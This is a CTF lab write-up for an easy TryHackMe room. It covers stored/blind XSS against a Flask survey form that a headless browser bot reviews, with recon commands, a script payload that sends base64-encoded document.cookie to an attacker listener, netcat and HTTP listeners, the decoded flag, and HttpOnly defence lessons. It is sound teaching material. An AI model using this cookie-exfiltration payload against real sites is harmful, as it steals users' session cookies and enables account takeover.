---
tags:
  - CTF
  - TryHackMe
  - writeup
  - xss
  - stored-xss
  - blind-xss
  - cookie-theft
  - javascript
  - web
  - flask
difficulty: Easy
platform: TryHackMe
date: 2026-04-03
status: Pwned ✅
flags:
  flag: "THM{XSS_CuP1d_Str1k3s_Ag41n}"
---

# Cupid's Matchmaker — TryHackMe

---

## Summary

Valentine's Day themed stored/blind XSS challenge from the "Love at First Breach 2026" event. A Flask web app on port 5000 hosts a personality survey form that claims "real humans" review every submission. The "human reviewer" is a HeadlessChrome bot that opens submitted surveys, executing any JavaScript in unsanitized input fields. Injecting a cookie-stealing XSS payload into the survey fields causes the bot's cookie (which contains the flag without HttpOnly protection) to be exfiltrated to the attacker's listener.

---

## Flags

| Flag | Value |
|------|-------|
| Flag | `THM{XSS_CuP1d_Str1k3s_Ag41n}` |

---

## Enumeration

```bash
nmap -sC -sV <TARGET_IP>
```

```
5000/tcp open  http    Werkzeug (Flask)
```

### Web Recon

```bash
gobuster dir -u http://<TARGET_IP>:5000/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

```
/admin
/login
/survey
/logout
```

The main page advertises a dating/matchmaking service. Key text:

> "Real humans read your personality survey and personally match you with compatible singles. Our dedicated matchmaking team reviews every submission."

The `/survey` endpoint presents a personality questionnaire with multiple text input fields.

> [!note] **"Real Humans Review" = Bot + Stored XSS**
> In CTFs, any claim that staff/admins/humans will review user-submitted content is a strong signal for stored or blind XSS. A headless browser bot simulates the "reviewer," executing whatever JavaScript you inject.

---

## Step 1 — Confirming the XSS Vector

Submit a basic XSS test payload in one of the survey fields:

```html
<script>alert(1)</script>
```

The submission is accepted. Since this is blind XSS (we can't see the reviewer's page), we won't see the alert ourselves, but the payload will fire when the bot reviews the survey.

---

## Step 2 — Cookie Exfiltration Payload

Craft a payload that sends the reviewer's cookies to an attacker-controlled listener:

```html
<script>fetch('http://<ATTACKER_IP>:8000/?cookie=' + btoa(document.cookie));</script>
```

Since we don't know which specific field the bot renders, paste the payload into **every input field** on the survey form.

> [!tip] **btoa() for Clean Exfiltration**
> `btoa(document.cookie)` base64-encodes the cookie before sending. This prevents special characters (`;`, `=`, spaces) from breaking the URL. Decode with `atob()` or `echo "<base64>" | base64 -d` on the receiving end.

---

## Step 3 — Setting Up the Listener

Start a simple HTTP server to catch the incoming request:

```bash
python3 -m http.server 8000
```

Or with netcat:

```bash
nc -lnvp 8000
```

Submit the survey and wait for the bot to review it (typically within 30-60 seconds).

---

## Step 4 — Decoding the Flag

The listener receives a request like:

```
GET /?cookie=VEhNe1hTU19DdVAxZF9TdHIxazNzX0FnNDFufQ== HTTP/1.1
User-Agent: HeadlessChrome/...
```

The User-Agent confirms the "reviewer" is HeadlessChrome. Decode the base64 cookie:

```bash
echo "VEhNe1hTU19DdVAxZF9TdHIxazNzX0FnNDFufQ==" | base64 -d
# THM{XSS_CuP1d_Str1k3s_Ag41n}
```

---

## Attack Chain Summary

```
Port 5000 Flask app → /survey (personality questionnaire)
  → "Real humans review every submission" (HeadlessChrome bot)
  → Inject <script>fetch(...document.cookie)</script> in all fields
  → Bot reviews survey → JS executes in bot's browser
  → Cookie exfiltrated to attacker's HTTP server
  → Base64 decode cookie → flag
```

---

## Key Concepts

**Stored / Blind XSS**

Stored XSS occurs when user-supplied input is saved server-side and later rendered in another user's browser without sanitization. Blind XSS is the variant where the attacker never sees the page where the payload executes (it fires in an admin panel, support ticket viewer, or in this case, a headless browser bot). The attacker must use an out-of-band exfiltration channel (HTTP callback, DNS exfiltration, webhook) to receive the stolen data. Tools like XSS Hunter automate this in real-world bug bounty programs.

**Cookie Theft via document.cookie**

`document.cookie` returns all cookies accessible to JavaScript for the current domain. If cookies lack the `HttpOnly` flag, JavaScript can read and exfiltrate them. This is why session cookies should always be set with `HttpOnly` (prevents JavaScript access), `Secure` (HTTPS only), and `SameSite` (prevents CSRF). In this room, the flag was stored directly in a cookie without `HttpOnly`, making exfiltration trivial.

**HeadlessChrome as a Bot Reviewer**

CTF rooms simulate admin/staff content review using headless browsers (Chromium, Puppeteer, Playwright). These bots navigate to user-submitted content just like a real browser would, executing all JavaScript. This is realistic: many real-world applications use similar architectures for content moderation, and blind XSS in these systems is a well-documented attack vector.

---

## Lessons Learned

1. **"A human will review this" is the universal CTF hint for stored XSS.** Any feature where admins, moderators, or support staff view user-submitted content (surveys, tickets, profiles, comments) is a stored XSS target. The "human" is always a headless browser bot.

2. **When in doubt, inject into every field.** If you don't know which field the bot renders, put the XSS payload in all of them. Extra callbacks from multiple fields just confirm the vulnerability more thoroughly.

3. **HttpOnly cookies prevent this entire attack class.** If the cookie had the `HttpOnly` flag, `document.cookie` would return an empty string and the exfiltration would fail entirely. This is a one-line fix with massive security impact.

4. **Base64 encode exfiltrated data to preserve special characters.** Using `btoa()` ensures that cookies containing `=`, `;`, and spaces don't break the exfiltration URL. Always decode on the receiving end.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `gobuster` | Directory enumeration |
| Browser | Survey submission with XSS payloads |
| `python3 -m http.server` | Listener for cookie exfiltration callback |
| `base64 -d` | Decoding exfiltrated cookie data |

---

*TryHackMe — Cupid's Matchmaker | Pwned*
